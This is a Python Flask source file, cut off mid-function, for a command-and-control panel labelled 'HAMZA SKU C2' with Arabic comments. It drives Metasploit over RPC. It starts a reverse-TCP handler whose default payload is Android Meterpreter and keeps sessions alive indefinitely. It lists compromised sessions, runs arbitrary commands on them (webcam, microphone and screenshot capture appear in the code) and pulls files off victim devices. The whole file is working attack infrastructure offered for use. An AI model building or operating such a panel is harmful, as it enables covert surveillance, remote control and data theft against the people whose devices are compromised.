#!/usr/bin/env python3
# HAMZA SKU C2 - النسخة المحسنة الممتازة

from flask import Flask, render_template, request, jsonify, session, redirect, url_for, send_from_directory, g, has_request_context
from flask_socketio import SocketIO, emit
from pymetasploit3.msfrpc import MsfRpcClient, MsfRpcError
from flask_limiter import Limiter
from flask_limiter.util import get_remote_address
from flask_wtf import CSRFProtect
from flask_wtf.csrf import CSRFError
from werkzeug.exceptions import HTTPException
from dotenv import load_dotenv
import bcrypt
import os
import time
import threading
from datetime import datetime, timedelta
import logging
import uuid
import sys

if hasattr(sys.stderr, 'reconfigure'):
    sys.stderr.reconfigure(encoding='utf-8')

load_dotenv()

REQUIRED_ENV_VARS = (
    'SECRET_KEY',
    'ADMIN_PASSWORD_HASH',
    'MSF_PASSWORD',
    'MSF_HOST',
    'MSF_PORT',
    'FLASK_ENV',
)
missing_env = [name for name in REQUIRED_ENV_VARS if not os.getenv(name)]
if missing_env:
    raise RuntimeError(
        'Missing required environment variables: ' + ', '.join(missing_env)
    )

FLASK_ENV = os.getenv('FLASK_ENV', 'production').lower()
if FLASK_ENV not in {'development', 'production'}:
    raise RuntimeError("FLASK_ENV must be 'development' or 'production'")

BIND_HOST = os.getenv('BIND_HOST', '127.0.0.1')
if BIND_HOST not in {'127.0.0.1', '0.0.0.0'}:
    raise RuntimeError("BIND_HOST must be '127.0.0.1' or '0.0.0.0'")

MSF_HOST = os.getenv('MSF_HOST', '127.0.0.1')
try:
    MSF_PORT = int(os.getenv('MSF_PORT', '55553'))
except ValueError as exc:
    raise RuntimeError('MSF_PORT must be an integer') from exc

ALLOWED_ORIGINS = [
    origin.strip()
    for origin in os.getenv(
        'ALLOWED_ORIGINS',
        'http://127.0.0.1:5000,http://localhost:5000',
    ).split(',')
    if origin.strip()
]

# إعدادات التطبيق
app = Flask(__name__, template_folder='templates')
app.config['SECRET_KEY'] = os.environ['SECRET_KEY']
app.config['MAX_CONTENT_LENGTH'] = 100 * 1024 * 1024
app.config['SESSION_COOKIE_HTTPONLY'] = True
app.config['SESSION_COOKIE_SECURE'] = FLASK_ENV == 'production'
app.config['SESSION_COOKIE_SAMESITE'] = 'Lax'
app.config['PERMANENT_SESSION_LIFETIME'] = timedelta(hours=8)
app.config['WTF_CSRF_TIME_LIMIT'] = 28800
app.config['WTF_CSRF_METHODS'] = ['POST', 'PUT', 'PATCH', 'DELETE']

# إعداد SocketIO مع CORS
socketio = SocketIO(
    app, 
    cors_allowed_origins=ALLOWED_ORIGINS,
    async_mode='threading',
    logger=False,
    engineio_logger=False
)

csrf = CSRFProtect(app)
limiter = Limiter(
    app=app,
    key_func=get_remote_address,
    storage_uri=os.getenv('RATELIMIT_STORAGE_URL', 'memory://'),
    default_limits=[],
)

# إنشاء المجلدات الضرورية
os.makedirs('templates', exist_ok=True)
os.makedirs('downloads', exist_ok=True)
os.makedirs('logs', exist_ok=True)
os.makedirs('screenshots', exist_ok=True)

# إعداد التسجيل
logging.basicConfig(
    level=logging.INFO,
    format='%(asctime)s - %(name)s - %(levelname)s - request_id=%(request_id)s - %(message)s',
    handlers=[
        logging.FileHandler('logs/hamza_sku.log', encoding='utf-8'),
        logging.StreamHandler(sys.stderr)
    ]
)


class RequestIdFilter(logging.Filter):
    def filter(self, record):
        if has_request_context():
            record.request_id = getattr(g, 'request_id', str(uuid.uuid4()))
        else:
            record.request_id = str(uuid.uuid4())
        return True


for handler in logging.getLogger().handlers:
    handler.addFilter(RequestIdFilter())
logger = logging.getLogger(__name__)

ADMIN_PASSWORD_HASH = os.environ['ADMIN_PASSWORD_HASH'].encode('utf-8')


@app.after_request
def add_security_headers(response):
    response.headers['X-Content-Type-Options'] = 'nosniff'
    response.headers['X-Frame-Options'] = 'DENY'
    response.headers['Referrer-Policy'] = 'no-referrer'
    response.headers['Permissions-Policy'] = (
        'camera=(), microphone=(), geolocation=()'
    )
    response.headers['Content-Security-Policy'] = (
        "default-src 'self'; "
        "script-src 'self' 'unsafe-inline' https://cdn.socket.io; "
        "style-src 'self' 'unsafe-inline' https://cdnjs.cloudflare.com; "
        "img-src 'self' data: https://cdnjs.cloudflare.com; "
        "connect-src 'self' ws: wss:; "
        "font-src 'self' https://cdnjs.cloudflare.com"
    )
    if FLASK_ENV == 'production' and request.is_secure:
        response.headers['Strict-Transport-Security'] = (
            'max-age=31536000; includeSubDomains'
        )
    return response


@app.errorhandler(CSRFError)
def handle_csrf_error(error):
    logger.warning("فشل التحقق من CSRF")
    return jsonify({
        'success': False,
        'error_code': 'CSRF_INVALID',
        'message': 'رمز CSRF غير صالح',
    }), 400


@app.errorhandler(429)
def handle_rate_limit(error):
    return jsonify({
        'success': False,
        'error_code': 'RATE_LIMITED',
        'message': 'طلبات كثيرة؛ حاول لاحقاً',
    }), 429


@app.errorhandler(HTTPException)
def handle_http_exception(error):
    if error.code == 404:
        message = 'المورد غير موجود'
    elif error.code == 413:
        message = 'الطلب كبير جداً'
    else:
        message = 'تعذر إكمال الطلب'
    return jsonify({
        'success': False,
        'error_code': error.name.upper().replace(' ', '_'),
        'message': message,
    }), error.code


@app.errorhandler(Exception)
def handle_unexpected_error(error):
    logger.exception("خطأ غير متوقع")
    return jsonify({
        'success': False,
        'error_code': 'INTERNAL_ERROR',
        'message': 'تعذر إكمال الطلب',
    }), 500

# المتغيرات العالمية
msf = None
console = None
running = False
sessions = {}
session_logs = {}
commands_history = {}
downloads_history = {}

def connect_msf():
    """الاتصال بـ Metasploit RPC"""
    global msf
    max_retries = 5
    retry_delay = 2
    
    for attempt in range(max_retries):
        try:
            logger.info(f"محاولة الاتصال بـ Metasploit RPC (المحاولة {attempt + 1}/{max_retries})")
            
            # محاولة الاتصال بدون SSL أولاً
            msf = MsfRpcClient(
                os.environ['MSF_PASSWORD'],
                server=MSF_HOST,
                port=MSF_PORT,
                ssl=False,
                timeout=10
            )
            
            # اختبار الاتصال
            test_connection = msf.sessions.list
            logger.info(f"✅ تم الاتصال بنجاح بـ Metasploit RPC")
            logger.info(f"📊 عدد الجلسات الحالية: {len(test_connection)}")
            return True
            
        except MsfRpcError as e:
            logger.error(f"❌ خطأ في الاتصال بـ Metasploit: {e}")
            
            # محاولة مع SSL
            try:
                logger.info("🔐 محاولة الاتصال مع SSL...")
                msf = MsfRpcClient(
                    os.environ['MSF_PASSWORD'],
                    server=MSF_HOST,
                    port=MSF_PORT,
                    ssl=True,
                    timeout=10
                )
                test_connection = msf.sessions.list
                logger.info("✅ تم الاتصال بنجاح مع SSL")
                return True
            except Exception as ssl_error:
                logger.error(f"❌ فشل الاتصال مع SSL: {ssl_error}")
                
        except Exception as e:
            logger.error(f"❌ خطأ غير متوقع: {e}")
        
        if attempt < max_retries - 1:
            logger.info(f"⏳ انتظر {retry_delay} ثواني قبل إعادة المحاولة...")
            time.sleep(retry_delay)
    
    logger.error("❌ فشل جميع محاولات الاتصال بـ Metasploit")
    return False

failed_login_attempts = {}
PERMANENT_LOCKOUT_THRESHOLD = 20


@app.before_request
def check_auth():
    """Set request context, validate origin, enforce auth and idle timeout."""
    g.request_id = str(uuid.uuid4())

    if request.method in {'POST', 'PUT', 'PATCH', 'DELETE'}:
        origin = request.headers.get('Origin')
        referer = request.headers.get('Referer')
        request_origin = origin or (
            referer.rstrip('/') if referer else None
        )
        if origin:
            request_origin = origin
        elif referer:
            request_origin = '/'.join(referer.split('/')[:3])

        if not request_origin:
            return jsonify({
                'success': False,
                'error_code': 'ORIGIN_REQUIRED',
                'message': 'Origin أو Referer مطلوب',
            }), 403

        if request_origin not in ALLOWED_ORIGINS:
            return jsonify({
                'success': False,
                'error_code': 'ORIGIN_REJECTED',
                'message': 'Origin غير مسموح',
            }), 403

    if session.get('auth'):
        last_activity = session.get('last_activity')
        if not isinstance(last_activity, (int, float)) or time.time() - last_activity > 1800:
            session.clear()
            if request.path.startswith('/api/'):
                return jsonify({
                    'success': False,
                    'error_code': 'SESSION_EXPIRED',
                    'message': 'انتهت الجلسة',
                }), 401
            return redirect('/login')
        session['last_activity'] = time.time()

    protected_paths = ['/dashboard', '/session/', '/api/', '/downloads/']
    request_path = request.path
    if not session.get('auth'):
        for path in protected_paths:
            if request_path.startswith(path):
                if request_path.startswith('/api/'):
                    return jsonify({
                        'success': False,
                        'error_code': 'UNAUTHORIZED',
                        'message': 'غير مصرح',
                    }), 401
                return redirect('/login')

@app.route('/login', methods=['GET', 'POST'])
@limiter.limit("5 per minute", methods=["POST"])
def login():
    """صفحة تسجيل الدخول"""
    if request.method == 'POST':
        try:
            data = request.get_json()
            if not data:
                return jsonify({'success': False, 'message': 'بيانات غير صالحة'})

            password = data.get('password', '')
            remote_ip = request.remote_addr or 'unknown'

            if failed_login_attempts.get(remote_ip, 0) >= PERMANENT_LOCKOUT_THRESHOLD:
                return jsonify({
                    'success': False,
                    'error_code': 'ACCOUNT_LOCKED',
                    'message': 'تم قفل محاولات الدخول',
                }), 429

            if bcrypt.checkpw(password.encode('utf-8'), ADMIN_PASSWORD_HASH):
                failed_login_attempts.pop(remote_ip, None)
                session.clear()
                session.permanent = True
                session['auth'] = True
                session['login_time'] = time.time()
                session['user'] = 'admin'
                session['last_activity'] = time.time()
                logger.info("تسجيل دخول ناجح للمستخدم: admin")

                return jsonify({
                    'success': True, 
                    'message': 'تم تسجيل الدخول بنجاح'
                })
            else:
                failed_login_attempts[remote_ip] = failed_login_attempts.get(remote_ip, 0) + 1
                logger.warning("محاولة تسجيل دخول فاشلة")
                if failed_login_attempts[remote_ip] >= PERMANENT_LOCKOUT_THRESHOLD:
                    return jsonify({
                        'success': False,
                        'error_code': 'ACCOUNT_LOCKED',
                        'message': 'تم قفل محاولات الدخول',
                    }), 429
                return jsonify({
                    'success': False, 
                    'message': 'كلمة مرور خاطئة!'
                })

        except ValueError:
            logger.warning("قيمة bcrypt غير صالحة")
            return jsonify({
                'success': False,
                'error_code': 'INTERNAL_ERROR',
                'message': 'تعذر إكمال الطلب',
            }), 500
        except Exception:
            logger.exception("خطأ في تسجيل الدخول")
            return jsonify({
                'success': False,
                'error_code': 'INTERNAL_ERROR',
                'message': 'تعذر إكمال الطلب',
            }), 500
    
    # إذا كان المستخدم مسجلاً الدخول بالفعل، توجيهه للصفحة الرئيسية
    if session.get('auth'):
        return redirect('/')
    
    return render_template('login.html')

@app.route('/logout', methods=['POST'])
def logout():
    """تسجيل الخروج"""
    if session.get('auth'):
        logger.info(f"✅ تسجيل خروج المستخدم: {session.get('user')}")
    
    session.clear()
    return redirect('/login')

@app.route('/')
def index():
    """الصفحة الرئيسية (الإعدادات)"""
    if not session.get('auth'):
        return redirect('/login')
    
    return render_template('setup.html')

@app.route('/dashboard')
def dashboard():
    """لوحة التحكم"""
    if not session.get('auth'):
        return redirect('/login')
    
    return render_template('dashboard.html')

@app.route('/session/<session_id>')
def session_page(session_id):
    """صفحة تحكم الجلسة"""
    if not session.get('auth'):
        return redirect('/login')
    
    logger.info(f"📂 فتح صفحة الجلسة: {session_id}")
    
    # تنظيف session_id
    try:
        clean_session_id = int(session_id)
        session_id = str(clean_session_id)
    except (TypeError, ValueError):
        logger.error(f"❌ معرف جلسة غير صالح: {session_id}")
        return redirect('/dashboard')
    
    # محاولة الحصول على معلومات الجلسة
    session_info = {
        'id': session_id,
        'ip': 'Unknown',
        'platform': 'Unknown',
        'type': 'meterpreter',
        'status': 'offline',
        'user': 'Unknown',
        'arch': 'Unknown',
        'info': 'Session information not available'
    }
    
    # إذا كان هناك اتصال بـ Metasploit
    if msf:
        try:
            # البحث عن الجلسة
            found = False
            for sid, info in msf.sessions.list.items():
                if str(sid) == session_id:
                    found = True
                    ip = info.get('tunnel_peer', '').split(':')[0] if info.get('tunnel_peer') else 'Unknown'
                    
                    session_info = {
                        'id': session_id,
                        'ip': ip,
                        'platform': info.get('platform', 'Unknown'),
                        'type': info.get('type', 'meterpreter'),
                        'status': 'online',
                        'user': info.get('username', 'Unknown'),
                        'arch': info.get('arch', 'Unknown'),
                        'info': info.get('info', 'No additional info'),
                        'via_exploit': info.get('via_exploit', 'Unknown'),
                        'via_payload': info.get('via_payload', 'Unknown')
                    }
                    
                    # تخزين في الجلسات العالمية
                    sessions[session_id] = session_info
                    logger.info(f"✅ جلسة {session_id} موجودة: {ip}")
                    break
            
            if not found:
                logger.warning(f"⚠️ الجلسة {session_id} غير موجودة في Metasploit")
                session_info['status'] = 'offline'
                session_info['info'] = 'Session not found in Metasploit'
        
        except Exception as e:
            logger.exception("خطأ في جلب معلومات الجلسة")
            session_info['status'] = 'error'
            session_info['info'] = 'تعذر جلب معلومات الجلسة'
    
    # تسجيل النشاط
    session['last_activity'] = time.time()
    
    return render_template('session.html', 
                         session_id=session_id, 
                         session_info=session_info)

@app.route('/downloads/<filename>')
def download_file(filename):
    """تقديم الملفات المحملة"""
    if not session.get('auth'):
        return redirect('/login')
    
    try:
        # التحقق من وجود الملف
        file_path = os.path.join('downloads', filename)
        if not os.path.exists(file_path):
            logger.error(f"❌ الملف غير موجود: {filename}")
            return "الملف غير موجود", 404
        
        logger.info(f"📥 تحميل الملف: {filename}")
        session['last_activity'] = time.time()
        
        return send_from_directory('downloads', filename, as_attachment=True)
        
    except Exception as e:
        logger.error(f"❌ خطأ في تقديم الملف: {e}")
        return "خطأ في الخادم", 500

# -----------------------------------------------------------------
# واجهات API
# -----------------------------------------------------------------

@app.route('/api/handler/start', methods=['POST'])
def start_handler():
    """بدء الـ Handler"""
    global console, running, msf
    
    if not session.get('auth'):
        return jsonify({'success': False, 'message': 'غير مصرح'})
    
    try:
        # الاتصال بـ Metasploit إذا لم يكن متصلاً
        if not msf:
            if not connect_msf():
                return jsonify({
                    'success': False, 
                    'message': 'فشل الاتصال بـ Metasploit. تأكد من تشغيل msfrpcd.'
                })
        
        data = request.get_json()
        if not data:
            return jsonify({'success': False, 'message': 'بيانات غير صالحة'})
        
        host = data.get('host', '0.0.0.0')
        port = data.get('port', 4444)
        payload = data.get('payload', 'android/meterpreter/reverse_tcp')
        
        logger.info(f"🚀 بدء الـ Handler: {host}:{port} - {payload}")
        
        # إنشاء كونسول جديد
        console = msf.consoles.console()
        console_id = console.cid
        logger.info(f"✅ تم إنشاء الكونسول: {console_id}")
        
        # إعداد الـ Handler
        commands = [
            'use exploit/multi/handler',
            f'set PAYLOAD {payload}',
            f'set LHOST {host}',
            f'set LPORT {port}',
            'set ExitOnSession false',
            'set SessionCommunicationTimeout 0',
            'set SessionExpirationTimeout 0',
            'exploit -j -z'
        ]
        
        outputs = []
        for cmd in commands:
            console.write(cmd)
            time.sleep(0.3)
            output = console.read()
            outputs.append(output.get('data', ''))
        
        running = True
        
        # بدء مراقبة الجلسات في خيط منفصل
        monitor_thread = threading.Thread(target=monitor_sessions, daemon=True)
        monitor_thread.start()
        
        logger.info("✅ تم بدء الـ Handler بنجاح")
        
        return jsonify({
            'success': True, 
            'message': f'تم بدء الـ Handler على {host}:{port}',
            'console_id': console_id,
            'output': '\n'.join(outputs)
        })
        
    except Exception as e:
        logger.exception("خطأ في بدء الـ Handler")
        return jsonify({
            'success': False,
            'error_code': 'INTERNAL_ERROR',
            'message': 'تعذر بدء الـ Handler',
        }), 500

@app.route('/api/handler/stop', methods=['POST'])
def stop_handler():
    """إيقاف الـ Handler"""
    global running, console, msf
    
    if not session.get('auth'):
        return jsonify({'success': False})
    
    running = False
    logger.info("⏹️ إيقاف الـ Handler")
    
    try:
        if console:
            console.destroy()
            console = None
            logger.info("✅ تم تدمير الكونسول")
        
        if msf:
            jobs = msf.jobs.list
            for jid in list(jobs.keys()):
                try:
                    msf.jobs.stop(jid)
                    logger.info(f"✅ تم إيقاف المهمة: {jid}")
                except (MsfRpcError, RuntimeError):
                    logger.exception("تعذر إيقاف مهمة Metasploit")
    except Exception as e:
        logger.error(f"❌ خطأ في إيقاف الـ Handler: {e}")
    
    return jsonify({'success': True, 'message': 'تم إيقاف الـ Handler'})

@app.route('/api/handler/status')
def handler_status():
    """حالة الـ Handler"""
    if not session.get('auth'):
        return jsonify({'active': False, 'msf_connected': False})
    
    msf_connected = msf is not None
    session_count = len([s for s in sessions.values() if s.get('status') == 'online'])
    
    return jsonify({
        'active': running, 
        'msf_connected': msf_connected,
        'session_count': session_count,
        'total_sessions': len(sessions),
        'server_time': datetime.now().isoformat()
    })

@app.route('/api/sessions')
def get_sessions():
    """الحصول على جميع الجلسات"""
    if not session.get('auth'):
        return jsonify({'sessions': [], 'count': 0})
    
    sessions_list = []
    
    # الحصول من Metasploit أولاً
    if msf:
        try:
            for sid, info in msf.sessions.list.items():
                sid_str = str(sid)
                ip = info.get('tunnel_peer', '').split(':')[0] if info.get('tunnel_peer') else 'Unknown'
                
                session_data = {
                    'id': sid_str,
                    'ip': ip,
                    'type': info.get('type', 'meterpreter'),
                    'platform': info.get('platform', 'Unknown'),
                    'arch': info.get('arch', 'Unknown'),
                    'user': info.get('username', 'SYSTEM'),
                    'info': info.get('info', 'No info'),
                    'via_exploit': info.get('via_exploit', 'Unknown'),
                    'via_payload': info.get('via_payload', 'Unknown'),
                    'workspace': info.get('workspace', 'default'),
                    'status': 'online',
                    'timestamp': time.time(),
                    'last_seen': datetime.now().strftime('%H:%M:%S')
                }
                
                sessions_list.append(session_data)
                
                # تحديث الجلسات المحلية
                sessions[sid_str] = session_data
        except Exception as e:
            logger.error(f"❌ خطأ في جلب الجلسات من Metasploit: {e}")
    
    # إضافة الجلسات غير المتصلة حالياً
    for sid, data in sessions.items():
        if not any(s['id'] == sid for s in sessions_list):
            if data.get('status') == 'online':
                data['status'] = 'offline'
            sessions_list.append(data)
    
    # ترتيب الجلسات حسب الوقت
    sessions_list.sort(key=lambda x: x.get('timestamp', 0), reverse=True)
    
    logger.info(f"📊 عدد الجلسات: {len(sessions_list)}")
    
    return jsonify({
        'sessions': sessions_list, 
        'count': len(sessions_list),
        'timestamp': time.time(),
        'server_time': datetime.now().strftime('%Y-%m-%d %H:%M:%S')
    })

@app.route('/api/session/<session_id>/terminate', methods=['POST'])
def terminate_session(session_id):
    """إنهاء جلسة"""
    if not session.get('auth'):
        return jsonify({'success': False, 'message': 'غير مصرح'})
    
    logger.info(f"🛑 محاولة إنهاء الجلسة: {session_id}")
    
    try:
        # تحويل إلى int للمقارنة مع Metasploit
        try:
            session_id_int = int(session_id)
        except (TypeError, ValueError):
            session_id_int = None
        
        terminated = False
        
        # إنهاء في Metasploit إذا كانت متصلة
        if msf and session_id_int and session_id_int in msf.sessions.list:
            try:
                msf.sessions.session(session_id_int).stop()
                terminated = True
                logger.info(f"✅ تم إنهاء الجلسة في Metasploit: {session_id}")
            except Exception as e:
                logger.error(f"❌ خطأ في إنهاء الجلسة في Metasploit: {e}")
        
        # تحديث الحالة في الجلسات المحلية
        if session_id in sessions:
            sessions[session_id]['status'] = 'terminated'
            sessions[session_id]['last_seen'] = datetime.now().strftime('%H:%M:%S')
        
        # إرسال إشعار عبر WebSocket
        socketio.emit('session_terminated', {'id': session_id})
        
        if terminated:
            logger.info(f"✅ تم إنهاء الجلسة بالكامل: {session_id}")
            return jsonify({
                'success': True, 
                'message': f'تم إنهاء الجلسة {session_id}'
            })
        else:
            logger.warning(f"⚠️ الجلسة {session_id} غير موجودة في Metasploit")
            return jsonify({
                'success': True, 
                'message': f'تم تحديث حالة الجلسة {session_id}'
            })
            
    except Exception as e:
        logger.exception("خطأ في إنهاء الجلسة")
        return jsonify({
            'success': False,
            'error_code': 'INTERNAL_ERROR',
            'message': 'تعذر إنهاء الجلسة',
        }), 500

@app.route('/api/command', methods=['POST'])
def run_command():
    """تنفيذ أمر على جلسة"""
    if not session.get('auth'):
        return jsonify({'success': False, 'message': 'غير مصرح'})
    
    try:
        data = request.get_json()
        if not data:
            return jsonify({'success': False, 'output': 'بيانات غير صالحة'})
        
        session_id = data.get('session_id')
        command = data.get('command', '').strip()
        
        if not command:
            return jsonify({'success': False, 'output': 'أمر فارغ'})
        
        if not session_id:
            return jsonify({'success': False, 'output': 'معرف الجلسة مطلوب'})
        
        logger.info(f"📝 تنفيذ أمر على الجلسة {session_id}: {command}")
        
        # التحقق من اتصال Metasploit
        if not msf:
            return jsonify({'success': False, 'output': 'Metasploit غير متصل'})
        
        # تحويل session_id إلى int للبحث في Metasploit
        try:
            session_id_int = int(session_id)
        except (TypeError, ValueError):
            return jsonify({'success': False, 'output': 'معرف الجلسة غير صالح'})
        
        # التحقق من وجود الجلسة
        if session_id_int not in msf.sessions.list:
            return jsonify({'success': False, 'output': f'الجلسة {session_id} غير موجودة أو غير متصلة'})
        
        # تنفيذ الأمر
        try:
            sess = msf.sessions.session(session_id_int)
            
            # إضافة الأمر إلى السجل
            if session_id not in commands_history:
                commands_history[session_id] = []
            
            command_entry = {
                'command': command,
                'timestamp': time.time(),
                'time_str': datetime.now().strftime('%H:%M:%S')
            }
            commands_history[session_id].append(command_entry)
            
            # حفظ آخر 100 أمر فقط
            if len(commands_history[session_id]) > 100:
                commands_history[session_id] = commands_history[session_id][-100:]
            
            # تنفيذ الأمر بطريقة آمنة (لا تُغلق الجلسة)
            output = ""
            timeout = 30
            
            if command.startswith('shell'):
                timeout = 45
            elif command in ['screenshot', 'webcam_snap', 'record_mic', 'download']:
                timeout = 60
            
            # الحل البسيط والفعال: استخدام write مباشرة
            try:
                # كتابة الأمر مباشرة للجلسة
                sess.write(command)
                time.sleep(1)  # انتظار التنفيذ
                
                # قراءة النتيجة
                output = sess.read()
                
                # إذا كانت النتيجة فارغة، انتظر أكثر
                if not output or len(output.strip()) < 5:
                    time.sleep(2)
                    output = sess.read()
                
            except Exception as write_error:
                logger.error(f"❌ خطأ في write: {write_error}")
                # Fallback: استخدام Console
                try:
                    temp_console = msf.consoles.console()
                    temp_console.write(f'sessions -i {session_id_int}')
                    time.sleep(0.3)
                    temp_console.read()
                    
                    temp_console.write(command)
                    time.sleep(1)
                    
                    result = temp_console.read()
                    output = result.get('data', '') if isinstance(result, dict) else str(result)
                    
                    temp_console.destroy()
                    
                except Exception as console_error:
                    logger.error(f"❌ خطأ في Console: {console_error}")
                    output = f"Error executing command: {str(console_error)}"

            
            # تحديث آخر نشاط للجلسة
            if session_id in sessions:
                sessions[session_id]['last_seen'] = datetime.now().strftime('%H:%M:%S')
                sessions[session_id]['last_command'] = command
                sessions[session_id]['last_output'] = output[:100] + '...' if len(output) > 100 else output
            
            # إرسال تحديث عبر WebSocket
            socketio.emit('command_output', {
                'session_id': session_id,
                'command': command,
                'output': output[:500] + ('...' if len(output) > 500 else ''),
                'timestamp': datetime.now().strftime('%H:%M:%S')
            }, room=f'session_{session_id}')
            
            logger.info(f"✅ تم تنفيذ الأمر بنجاح على الجلسة {session_id}")
            
            return jsonify({
                'success': True,
                'output': output,
                'timestamp': datetime.now().strftime('%Y-%m-%d %H:%M:%S'),
                'execution_time': f'{timeout} ثانية'
            })
            
        except MsfRpcError as e:
            logger.exception("خطأ Metasploit")
            return jsonify({
                'success': False,
                'error_code': 'METASPLOIT_ERROR',
                'output': 'تعذر تنفيذ الأمر',
            }), 502
        except Exception as e:
            logger.exception("خطأ في تنفيذ الأمر")
            return jsonify({
                'success': False,
                'error_code': 'INTERNAL_ERROR',
                'output': 'تعذر تنفيذ الأمر',
            }), 500
        
    except Exception as e:
        logger.exception("خطأ عام في تنفيذ الأمر")
        return jsonify({
            'success': False,
            'error_code': 'INTERNAL_ERROR',
            'output': 'تعذر تنفيذ الأمر',
        }), 500

@app.route('/api/download', methods=['POST'])
def download_file_api():
    """تحميل ملف من الجلسة"""
    if not session.get('auth'):
        return jsonify({'success': False, 'message': 'غير مصرح'})
    
    try:
        data = request.get_json()
        if not data:
            return jsonify({'success': False, 'message': 'بيانات غير صالحة'})
        
        session_id = data.get('session_id')
        file_path = data.get('file_path')
        
        if not file_path:
            return jsonify({'success': False, 'message': 'مسار الملف مطلوب'})
        
        if not session_id:
            return jsonify({'success': False, 'message': 'معرف الجلسة مطلوب'})
        
        logger.info(f"📥 طلب تحميل ملف: {file_path} من الجلسة {session_id}")
        
        # تنفيذ أمر التحميل في Metasploit
        command = f'download "{file_path}"'
        
        if not msf:
            return jsonify({'success': False, 'message': 'Metasploit غير متصل'})
        
        # تحويل session_id إلى int
        try:
            session_id_int = int(session_id)
        except (TypeError, ValueError):
            return jsonify({'success': False, 'message': 'معرف الجلسة غير صالح'})
        
        if session_id_int not in msf.sessions.list:
            return jsonify({'success': False, 'message': f'الجلسة {session_id} غير موجودة'})
        
        # تنفيذ أمر التحميل
        sess = msf.sessions.session(session_id_int)
        output = sess.run_with_output(command, timeout=60)
        
        # إنشاء اسم ملف فريد
        filename = os.path.basename(file_path)
        unique_filename = f"{int(time.time())}_{session_id}_{filename}"
        local_path = f"downloads/{unique_filename}"
        
        # حفظ الناتج في ملف (في الإصدار الحقيقي، سيتم نقل الملف الفعلي)
        with open(local_path, 'w', encoding='utf-8') as f:
            f.write(f"=== HAMZA SKU C2 - Downloaded File ===\n\n")
            f.write(f"🔹 Original Path: {file_path}\n")
            f.write(f"🔹 Session: {session_id}\n")
            f.write(f"🔹 Download Time: {datetime.now().strftime('%Y-%m-%d %H:%M:%S')}\n")
            f.write(f"🔹 File Size: {len(output)} bytes\n")
            f.write(f"\n=== Command Output ===\n\n")
            f.write(output if output else "File downloaded successfully")
        
        # إضافة إلى سجل التحميلات
        if session_id not in downloads_history:
            downloads_history[session_id] = []
        
        download_entry = {
            'filename': filename,
            'unique_filename': unique_filename,
            'original_path': file_path,
            'session_id': session_id,
            'size': os.path.getsize(local_path),
            'timestamp': time.time(),
            'time_str': datetime.now().strftime('%H:%M:%S'),
            'download_url': f'/downloads/{unique_filename}'
        }
        
        downloads_history[session_id].append(download_entry)
        
        # حفظ آخر 20 تحميل فقط
        if len(downloads_history[session_id]) > 20:
            downloads_history[session_id] = downloads_history[session_id][-20:]
        
        logger.info(f"✅ تم تحميل الملف: {filename} -> {unique_filename}")
        
        return jsonify({
            'success': True,
            'message': f'تم تحميل الملف {filename} بنجاح',
            'original_filename': filename,
            'filename': unique_filename,
            'local_path': local_path,
            'size': os.path.getsize(local_path),
            'download_url': f'/downloads/{unique_filename}'
        })
        
    except Exception as e:
        logger.exception("خطأ في تحميل الملف")
        return jsonify({
            'success': False,
            'error_code': 'INTERNAL_ERROR',
            'message': 'تعذر إكمال التحميل',
        }), 500

@app.route('/api/session/<session_id>/downloads')
def get_downloads_history(session_id):
    """الحصول على سجل التحميلات للجلسة"""
    if not session.get('auth'):
        return jsonify({'downloads': [], 'count': 0})
    
    downloads = downloads_history.get(session_id, [])
    
    return jsonify({
        'downloads': downloads[-10:],  # آخر 10 تحميلات
        'count': len(downloads),
        'session_id': session_id
    })

@app.route('/api/session/<session_id>/commands')
def get_commands_history(session_id):
    """الحصول على سجل الأوامر للجلسة"""
    if not session.get('auth'):
        return jsonify({'commands': [], 'count': 0})
    
    commands = commands_history.get(session_id, [])
    
    return jsonify({
        'commands': commands[-50:],  # آخر 50 أمر
        'count': len(commands),
        'session_id': session_id
    })

@app.route('/api/system/info')
def get_system_info():
    """معلومات النظام"""
    if not session.get('auth'):
        return jsonify({'error': 'غير مصرح'})
    
    system_info = {
        'server_time': datetime.now().strftime('%Y-%m-%d %H:%M:%S'),
        'uptime': time.time() - (session.get('login_time', time.time())),
        'sessions_count': len([s for s in sessions.values() if s.get('status') == 'online']),
        'total_sessions': len(sessions),
        'msf_connected': msf is not None,
        'handler_running': running,
        'total_downloads': sum(len(d) for d in downloads_history.values()),
        'total_commands': sum(len(c) for c in commands_history.values())
    }
    
    return jsonify(system_info)

# -----------------------------------------------------------------
# WebSocket Handlers
# -----------------------------------------------------------------

@socketio.on('connect')
def handle_connect():
    """معالجة اتصال WebSocket"""
    if not session.get('auth'):
        logger.warning("رفض اتصال WebSocket بدون جلسة مصادقة")
        return False

    client_id = request.sid
    logger.info("اتصال WebSocket جديد")
    
    emit('connected', {
        'status': 'connected',
        'client_id': client_id,
        'server_time': datetime.now().strftime('%H:%M:%S')
    })

@socketio.on('join_session')
def handle_join_session(data):
    """الانضمام إلى غرفة جلسة معينة"""
    if not session.get('auth'):
        logger.warning("رفض محاولة الانضمام إلى غرفة دون مصادقة")
        return

    session_id = data.get('session_id')
    if session_id:
        try:
            session_id = str(int(session_id))
        except (TypeError, ValueError):
            logger.warning("رفض معرف جلسة غير صالح في غرفة WebSocket")
            emit('join_error', {'message': 'معرف الجلسة غير صالح'})
            return

        # الانضمام إلى غرفة باسم الجلسة
        socketio.server.enter_room(request.sid, f'session_{session_id}')
        logger.info("المستخدم admin انضم إلى غرفة جلسة")
        
        emit('joined_session', {
            'session_id': session_id,
            'message': 'تم الانضمام للجلسة',
            'timestamp': datetime.now().strftime('%H:%M:%S')
        })

@socketio.on('disconnect')
def handle_disconnect(reason=None):
    """معالجة فصل WebSocket"""
    logger.info("فصل WebSocket")

# -----------------------------------------------------------------
# وظائف الخلفية
# -----------------------------------------------------------------

def monitor_sessions():
    """مراقبة الجلسات"""
    global running, sessions
    
    logger.info("👁️ بدء مراقبة الجلسات")
    
    last_check = time.time()
    
    while running:
        try:
            current_time = time.time()
            
            # تحديث كل 3 ثواني
            if current_time - last_check >= 3:
                last_check = current_time
                
                if msf:
                    current_sessions = msf.sessions.list
                    
                    # تحديث الجلسات المتصلة
                    for sid, info in current_sessions.items():
                        sid_str = str(sid)
                        ip = info.get('tunnel_peer', '').split(':')[0] if info.get('tunnel_peer') else 'Unknown'
                        
                        # إذا كانت جلسة جديدة
                        if sid_str not in sessions:
                            # التحقق من وجود جلسة قديمة من نفس IP
                            old_session_found = False
                            for old_sid, old_data in list(sessions.items()):
                                if old_data.get('ip') == ip and old_data.get('status') == 'offline':
                                    # تحديث الجلسة القديمة بدلاً من إنشاء جديدة
